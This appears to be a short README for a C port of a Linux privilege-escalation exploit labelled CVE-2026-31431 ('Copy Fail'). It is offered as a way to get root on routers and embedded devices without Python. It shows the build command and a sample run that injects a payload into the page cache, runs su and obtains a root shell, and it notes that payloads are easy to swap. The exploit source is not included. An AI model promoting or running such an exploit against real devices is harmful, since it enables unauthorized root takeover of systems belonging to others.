# CVE-2026-31431: Copy Fail in C

Need root access on a router or embedded Linux device? Want to use CVE-2026-31431/Copy Fail but Python isn't available? No need to worry.

```
test@test-ubuntu:~/$ make
gcc -Wall -O2 -o exploit exploit.c
test@test-ubuntu:~/$ ./exploit 
Injecting payload into page cache...
Attempting to execute su...
# id
uid=0(root) gid=1000(test) groups=1000(test),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),101(lxd),988(docker)
```

This is just a straight re-implementation in C. Got rid of the decompression to make it simpler and easier to swap out payloads. 